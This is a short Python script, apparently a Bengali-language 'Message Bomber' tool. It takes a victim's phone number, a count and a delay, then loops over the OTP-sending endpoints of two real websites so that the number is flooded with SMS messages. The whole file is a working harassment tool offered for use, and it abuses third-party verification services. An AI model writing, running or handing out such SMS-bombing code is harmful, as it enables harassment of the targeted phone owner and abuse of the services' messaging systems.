import requests
import time

G  = "\033[92m"
C  = "\033[96m"
R  = "\033[91m"
Y  = "\033[93m"
B  = "\033[1m"
RS = "\033[0m"

def message_bomb():
    print(C + B + """
╔══════════════════════════════════════╗
║      Message Bomber                  ║
╚══════════════════════════════════════╝
""" + RS)

    number = input(C + "  Phone number দিন (যেমন: +8801XXXXXXXXX) → " + RS).strip()
    count  = input(C + "  কতটা message পাঠাবেন → " + RS).strip()
    delay  = input(C + "  প্রতিটার মাঝে delay (seconds) → " + RS).strip()

    try:
        count = int(count)
        delay = float(delay)
    except ValueError:
        print(R + "  [!] ভুল input।" + RS)
        input(G + "\n  Enter চাপুন..." + RS)
        return

    apis = [
        {
            "url"   : "https://user.sohojsheba.com/api/auth/send-otp?mobile=" + number,
            "method": "GET",
        },
        {
            "url"   : "https://www.indiamart.com/api/auth/register/mobile-otp",
            "method": "POST",
            "data"  : {"mobile": number, "type": "sms"},
        },
    ]

    print(Y + "\n  [*] " + number + " এ " + str(count) + "টি message পাঠানো হচ্ছে...\n" + RS)
    sent = 0

    for i in range(count):
        for api in apis:
            try:
                if api["method"] == "POST":
                    requests.post(api["url"], json=api.get("data", {}), timeout=5)
                else:
                    requests.get(api["url"], timeout=5)
                sent += 1
                bar = "#" * int((sent / (count * len(apis))) * 20)
                print(G + "\r  [" + bar.ljust(20) + "] " + str(sent) + " sent" + RS, end="", flush=True)
            except Exception:
                pass
        time.sleep(delay)

    print(G + "\n\n  [✓] সম্পন্ন। " + str(sent) + "টি request পাঠানো হয়েছে।\n" + RS)
    input(G + "  Enter চাপুন..." + RS)
